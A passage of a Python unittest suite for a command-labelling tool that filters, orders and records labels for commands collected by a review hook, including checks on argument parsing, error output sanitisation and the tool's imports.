                _, out, _ = self.run_tool("q", argv=argv)
                self.assertEqual(["%032x" % 2], [line.rsplit(" ", 1)[1] for line in self.shown(out)])

    def test_skipped_alone_is_unchanged_and_does_not_look_at_the_verdicts(self):
        self.add(collected(1, command_sha256=H1), collected(2, command_sha256=H2))
        self.verdict(H1)
        self.label_row(1, "skip")
        self.label_row(2, "skip")
        _, out, _ = self.run_tool("q", argv=["--skipped"])
        self.assertEqual(1, len(self.shown(out)))  # the first is shown and the owner quits
        self.assertIn("2 commands to label", out)
        self.assertNotIn("the hook allowed", out)

    def test_unreadable_lines_of_the_verdicts_are_counted_with_the_others(self):
        self.add(collected(1, command_sha256=H1))
        self.verdict(H1)
        with open(os.path.join(self.store.data_dir(self.home), "verdicts.jsonl"), "ab") as handle:
            handle.write(b"not json\n")
        _, out, _ = self.run_tool("s", argv=["--allowed"])
        self.assertIn("1 line", out)

    def test_a_verdict_file_the_store_refuses_ends_the_tool_with_1_and_a_fixed_note_and_writes_nothing(self):
        self.add(collected(1, command_sha256=H1))
        real = self.label.store.read

        def refusing(name, home=None):
            if name == "verdicts.jsonl":
                raise self.store.StoreError("déjà \x1b[31m the verdicts are damaged")
            return real(name, home)

        with unittest.mock.patch.object(self.label.store, "read", refusing):
            code, out, err = self.run_tool("r", argv=["--allowed"])
        self.assertEqual(1, code)
        self.assertEqual("", out)
        self.assertIn("cannot be read", err)
        for char in err:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))
        self.assertEqual([], self.labels())

    def test_the_default_run_does_not_open_the_verdicts(self):
        self.add(collected(1))
        asked = []
        real = self.label.store.read

        def watching(name, home=None):
            asked.append(name)
            return real(name, home)

        with unittest.mock.patch.object(self.label.store, "read", watching):
            self.run_tool("s")
            self.run_tool("q", argv=["--skipped"])
        self.assertNotIn("verdicts.jsonl", asked)
        self.assertEqual(["collected.jsonl", "labels.jsonl"] * 2, asked)

    def test_only_the_known_options_each_once_are_accepted(self):
        self.add(collected(1, command_sha256=H1))
        self.verdict(H1)
        for argv in (["--allowed", "--allowed"], ["--allowed", "x"], ["--allowed", "--other"], ["--skipped", "--allowed", "--skipped"]):
            with self.subTest(argv=argv), unittest.mock.patch.object(self.label.store, "read", side_effect=AssertionError("read")) as read:
                code, out, err = self.run_tool("r", argv=argv)
                self.assertEqual((2, ""), (code, out))
                self.assertIn("usage: label.py [--allowed] [--skipped]", err)
                read.assert_not_called()
        self.assertEqual([], self.labels())

    def test_without_a_terminal_the_option_is_refused_too_and_reads_nothing(self):
        self.add(collected(1, command_sha256=H1))
        self.verdict(H1)
        with unittest.mock.patch.object(self.label.store, "read", side_effect=AssertionError("read")) as read:
            code, out, err = self.run_tool(stdin=io.StringIO("r\n"), stdout=io.StringIO(), argv=["--allowed"])
        self.assertEqual(2, code)
        self.assertIn("terminal", err)
        read.assert_not_called()
        self.assertEqual([], self.labels())

    def test_labelling_a_command_shown_by_allowed_writes_one_whole_row_for_its_id(self):
        self.add(collected(1, command_sha256=H1), collected(2, command_sha256=H2))
        self.verdict(H2)
        code, _, _ = self.run_tool("w too wide", argv=["--allowed"])
        self.assertEqual(0, code)
        rows = self.labels()
        self.assertEqual([("%032x" % 2, "wrong", "too wide")], [(r["id"], r["label"], r["note"]) for r in rows])

    def test_a_handle_is_shown_as_a_handle_with_its_id_when_its_hash_was_allowed(self):
        self.add(handle_row(5, command_sha256=H1))
        self.verdict(H1)
        _, out, _ = self.run_tool("s", argv=["--allowed"])
        self.assertIn("handle:", out)
        self.assertTrue(self.shown(out)[0].endswith("   id %032x" % 5))

    def test_the_id_goes_through_the_cleaner(self):
        """The store only takes an id of 32 hexadecimal characters, but the tool does not rely on it: the header prints the id through
        `visible`, as it prints the time and the rule."""
        with open(LABEL, "rb") as handle:
            text = handle.read().decode()
        self.assertEqual(2, text.count('visible(row["id"], 40)'))  # the ordinary header and the handle's


SECRET, DIRECTED = "no_secret_lines", "no_reviewer_directed_text"
USAGE_LINE = "usage: label.py [--allowed] [--skipped] [--newest] [--check <name>]"


class NewestAndCheck(Base):
    """Plan `2026-12-19-label-the-newest-declines-first`, increment A. `--newest` shows the queue in the reverse of the order it has
    without it, and `--check <name>` keeps the rows whose failed checks include the name. Written before the code."""

    def setUp(self):
        super().setUp()
        # Five commands of five ages: a secret decline, a directed-text decline, both, an approve, and a handle (a secret decline).
        self.add(collected(1, verdict="decline", failed_checks=[SECRET], command_sha256=H1),
                 collected(2, verdict="decline", failed_checks=[DIRECTED], command_sha256=H2),
                 collected(3, verdict="decline", failed_checks=[SECRET, DIRECTED], command_sha256=H3),
                 collected(4, command_sha256=H1),
                 handle_row(5, command_sha256=H2))

    def ids(self, out):
        return [int(line.rsplit(" ", 1)[1], 16) for line in out.splitlines() if " of " in line and "rule " in line]

    def count_line(self, out):
        return [line for line in out.splitlines() if " to label" in line or line.startswith("Nothing")]

    def run_all(self, argv):
        """The whole queue shown, each command skipped, and no label written, so the next call sees the same rows."""
        with unittest.mock.patch.object(self.label.store, "append"):
            code, out, err = self.run_tool(*(["s"] * 6), argv=argv)
        self.assertEqual((0, ""), (code, err))
        return out

    def verdict(self, sha):
        self.store.append("verdicts.jsonl", {"ts": "2026-10-30T01:02:03Z", "command_sha256": sha, "outcome": "reviewed",
                                             "verdict": "approve", "failed_checks": [], "reason": "ok", "reviewed": True,
                                             "no_review_reason": None, "answer": "allow"}, self.home)

    def test_without_the_new_options_the_order_and_the_count_line_are_as_before(self):
        out = self.run_all([])
        self.assertEqual([1, 2, 3, 4, 5], self.ids(out))
        self.assertEqual(["5 commands to label."], self.count_line(out))

    def test_newest_reverses_the_queue_and_numbers_it_in_the_order_shown(self):
        out = self.run_all(["--newest"])
        self.assertEqual([5, 4, 3, 2, 1], self.ids(out))
        self.assertEqual(["5 commands to label (newest first)."], self.count_line(out))
        headers = [line for line in out.splitlines() if " of 5 " in line and "rule " in line]
        self.assertEqual(["%d of 5" % n for n in (1, 2, 3, 4, 5)], [line.split("   ")[0] for line in headers])

    def test_check_keeps_the_rows_whose_failed_checks_include_the_name_handles_too(self):
        out = self.run_all(["--check", SECRET])
        self.assertEqual([1, 3, 5], self.ids(out))
        self.assertEqual(["3 commands to label (failed check no_secret_lines)."], self.count_line(out))
        self.assertIn("handle:", out)
        self.assertEqual([2, 3], self.ids(self.run_all(["--check", DIRECTED])))

    def test_check_and_newest_together_filter_first_and_then_reverse(self):
        out = self.run_all(["--newest", "--check", SECRET])
        self.assertEqual([5, 3, 1], self.ids(out))
        self.assertEqual(["3 commands to label (failed check no_secret_lines) (newest first)."], self.count_line(out))
        self.assertEqual([5, 3, 1], self.ids(self.run_all(["--check", SECRET, "--newest"])))

    def test_every_option_together_names_each_in_the_fixed_order(self):
        self.verdict(H1)
        self.verdict(H2)
        out = self.run_all(["--newest", "--allowed", "--check", SECRET])
        self.assertEqual([5, 1], self.ids(out))  # rows 1 (H1) and 5 (H2) are allowed and carry the secret check; row 3 is not allowed
        self.assertEqual(["2 commands to label (the hook allowed each one) (failed check no_secret_lines) (newest first)."],
                         self.count_line(out))

    def test_allowed_with_newest_alone_adds_only_its_own_parenthetical(self):
        self.verdict(H1)
        out = self.run_all(["--allowed", "--newest"])
        self.assertEqual([4, 1], self.ids(out))
        self.assertEqual(["2 commands to label (the hook allowed each one) (newest first)."], self.count_line(out))

    def test_skipped_has_no_parenthetical_and_combines_with_the_new_options(self):
        for number in (1, 3, 5):
            self.store.append("labels.jsonl", {"id": "%032x" % number, "label": "skip", "ts": "2026-10-30T02:00:00Z"}, self.home)
        out = self.run_all(["--skipped", "--newest"])
        self.assertEqual([5, 3, 1], self.ids(out))
        self.assertEqual(["3 commands to label (newest first)."], self.count_line(out))
        out = self.run_all(["--skipped", "--check", DIRECTED, "--newest"])
        self.assertEqual([3], self.ids(out))
        self.assertEqual(["1 command to label (failed check no_reviewer_directed_text) (newest first)."], self.count_line(out))

    def test_skipped_allowed_check_and_newest_all_together(self):
        self.verdict(H1)
        self.verdict(H2)
        for number in (1, 2, 4, 5):
            self.store.append("labels.jsonl", {"id": "%032x" % number, "label": "skip", "ts": "2026-10-30T02:00:00Z"}, self.home)
        out = self.run_all(["--check", SECRET, "--skipped", "--newest", "--allowed"])
        self.assertEqual([5, 1], self.ids(out))  # skipped and allowed: 1, 2, 4, 5; with the secret check: 1, 5; reversed
        self.assertEqual(["2 commands to label (the hook allowed each one) (failed check no_secret_lines) (newest first)."],
                         self.count_line(out))

    def test_a_labelled_command_is_not_shown_and_a_label_goes_to_the_id_shown(self):
        code, out, _ = self.run_tool("w too wide", "q", argv=["--newest", "--check", SECRET])
        self.assertEqual(0, code)
        self.assertEqual([("%032x" % 5, "wrong", "too wide")], [(r["id"], r["label"], r["note"]) for r in self.labels()])
        out = self.run_all(["--newest", "--check", SECRET])
        self.assertEqual([3, 1], self.ids(out))

    def test_a_name_no_row_carries_gives_the_empty_line_that_names_it_and_exits_0(self):
        code, out, err = self.run_tool(argv=["--check", "no_such_check"])
        self.assertEqual((0, ""), (code, err))
        self.assertEqual(["Nothing to label with the failed check no_such_check."], self.count_line(out))
        self.verdict(H1)
        _, out, _ = self.run_tool(argv=["--allowed", "--check", "no_such_check", "--newest"])
        self.assertEqual(["Nothing the hook allowed is waiting to be labelled with the failed check no_such_check."],
                         self.count_line(out))
        _, out, _ = self.run_tool(argv=["--newest", "--check", "a" * 64])
        self.assertEqual(["Nothing to label with the failed check %s." % ("a" * 64)], self.count_line(out))

    def test_the_empty_line_without_the_check_is_as_before(self):
        for number in (1, 2, 3, 4, 5):
            self.store.append("labels.jsonl", {"id": "%032x" % number, "label": "right", "ts": "2026-10-30T02:00:00Z"}, self.home)
        for argv in ([], ["--newest"]):
            _, out, _ = self.run_tool(argv=argv)
            self.assertEqual(["Nothing to label."], self.count_line(out))
        _, out, _ = self.run_tool(argv=["--allowed", "--newest"])
        self.assertEqual(["Nothing the hook allowed is waiting to be labelled."], self.count_line(out))

    def test_only_the_known_forms_are_accepted_and_nothing_is_read_for_the_rest(self):
        refused = (["--check"], ["--check", "--allowed"], ["--check", "--newest"], ["--check", "Bad"], ["--check", "1x"],
                   ["--check", "a-b"], ["--check", ""], ["--check", "a" * 65], ["--check", "a\n"], ["--check", "_a"],
                   ["--check=no_secret_lines"], ["--check", "a", "--check", "b"], ["--check", "a", "--check", "a"],
                   ["--newest", "--newest"], ["--newest", "x"], ["--newest", "--other"], ["--check", SECRET, "x"],
                   ["--allowed", "--check"])
        for argv in refused:
            with self.subTest(argv=argv), unittest.mock.patch.object(self.label.store, "read", side_effect=AssertionError("read")) as read:
                code, out, err = self.run_tool("r", argv=argv)
                self.assertEqual((2, ""), (code, out))
                self.assertIn(USAGE_LINE, err)
                read.assert_not_called()
        self.assertEqual([], self.labels())

    def test_a_name_of_the_longest_shape_and_the_shapes_the_store_takes_are_accepted(self):
        for name in ("a", "a" * 64, "a0_b", "no_secret_lines"):
            with self.subTest(name=name):
                code, _, err = self.run_tool(argv=["--check", name])
                self.assertEqual((0, ""), (code, err))

    def test_the_arguments_are_checked_before_the_terminal(self):
        with unittest.mock.patch.object(self.label.store, "read", side_effect=AssertionError("read")) as read:
            code, out, err = self.run_tool(stdin=io.StringIO("r\n"), stdout=io.StringIO(), argv=["--check", "Bad"])
            self.assertEqual((2, ""), (code, out))
            self.assertIn(USAGE_LINE, err)
            code, out, err = self.run_tool(stdin=io.StringIO("r\n"), stdout=io.StringIO(), argv=["--newest", "--check", SECRET])
            self.assertEqual((2, ""), (code, out))
            self.assertIn("terminal", err)
            read.assert_not_called()
        self.assertEqual([], self.labels())

    def test_the_new_options_read_the_same_two_files_as_the_default_run(self):
        asked = []
        real = self.label.store.read

        def watching(name, home=None):
            asked.append(name)
            return real(name, home)

        with unittest.mock.patch.object(self.label.store, "read", watching):
            self.run_tool("q", argv=["--newest", "--check", SECRET])
        self.assertEqual(["collected.jsonl", "labels.jsonl"], asked)

    def test_the_usage_line_of_the_old_options_is_kept_as_its_beginning(self):
        self.assertTrue(USAGE_LINE.startswith("usage: label.py [--allowed] [--skipped]"))
        with open(LABEL, "rb") as handle:
            self.assertIn(USAGE_LINE.encode(), handle.read())


class Interrupting(Base):
    def test_an_interrupt_ends_the_tool_with_130_and_leaves_only_whole_rows(self):
        self.add(collected(1), collected(2))

        class Interrupted(Tty):
            def __init__(self):
                super().__init__("r\n")
                self.reads = 0

            def readline(self, *args):
                self.reads += 1
                if self.reads > 1:
                    raise KeyboardInterrupt()
                return super().readline(*args)

        code, _, _ = self.run_tool(stdin=Interrupted())
        self.assertEqual(130, code)
        rows, skipped = self.store.read("labels.jsonl", self.home)
        self.assertEqual((1, 0), (len(rows), skipped))

    def test_a_store_that_cannot_be_written_stops_the_tool_with_1_and_a_fixed_note(self):
        self.add(collected(1))
        with unittest.mock.patch.object(self.label.store, "append", side_effect=self.store.StoreError("disk full")):
            code, _, err = self.run_tool("r")
        self.assertEqual(1, code)
        self.assertIn("disk full", err)
        self.assertNotIn("Add it", err)

    def test_what_the_tool_says_on_standard_error_is_printable_ascii_whatever_the_store_says(self):
        self.add(collected(1))
        message = "déjà vu \x1b[31m ‮ in /home/é"
        with unittest.mock.patch.object(self.label.store, "append", side_effect=self.store.StoreError(message)):
            code, _, err = self.run_tool("r")
        self.assertEqual(1, code)
        self.assertTrue(err.strip())
        for char in err:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))
        self.assertIn("\\x1b", err)
        with unittest.mock.patch.object(self.label.store, "read", side_effect=self.store.StoreError(message)):
            code, _, err = self.run_tool("r")
        self.assertEqual(1, code)
        for char in err:
            self.assertTrue(char == "\n" or " " <= char <= "~", repr(char))

    def test_input_that_is_not_text_ends_the_tool_with_1_and_says_so(self):
        self.add(collected(1))

        class Bad(Tty):
            def readline(self, *args):
                raise UnicodeDecodeError("utf-8", b"\xff", 0, 1, "invalid start byte")

        code, out, err = self.run_tool(stdin=Bad())
        self.assertEqual(1, code)
        self.assertIn("could not be read", err)
        self.assertEqual([], self.labels())

    def test_a_store_that_cannot_be_read_stops_the_tool_with_1(self):
        os.makedirs(os.path.join(self.home, ".config", "project-workbench", "action-review"), mode=0o755)
        os.chmod(os.path.join(self.home, ".config", "project-workbench"), 0o700)
        os.chmod(os.path.join(self.home, ".config", "project-workbench", "action-review"), 0o755)
        code, _, err = self.run_tool("r")
        self.assertEqual(1, code)
        self.assertTrue(err.strip())


class Source(Base):
    def test_it_imports_only_the_standard_library_and_the_store_beside_it(self):
        import ast
        with open(LABEL, "rb") as handle:
            tree = ast.parse(handle.read())
        names = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Import):
                names.update(alias.name.split(".")[0] for alias in node.names)
            elif isinstance(node, ast.ImportFrom):
                self.assertEqual(0, node.level)
                names.add((node.module or "").split(".")[0])
        allowed = set(sys.stdlib_module_names) | {"shadow_store"}
        self.assertTrue(names <= allowed, sorted(names - allowed))

    def test_it_starts_no_program_and_reads_no_file_but_the_store(self):
        with open(LABEL, "rb") as handle:
            text = handle.read().decode()
        for word in ("subprocess", "os.system", "os.popen", "eval(", "exec(", "open("):
            self.assertNotIn(word, text, word)


def os_remove(directory, name):
    os.remove(os.path.join(directory, name))


if __name__ == "__main__":
    unittest.main()
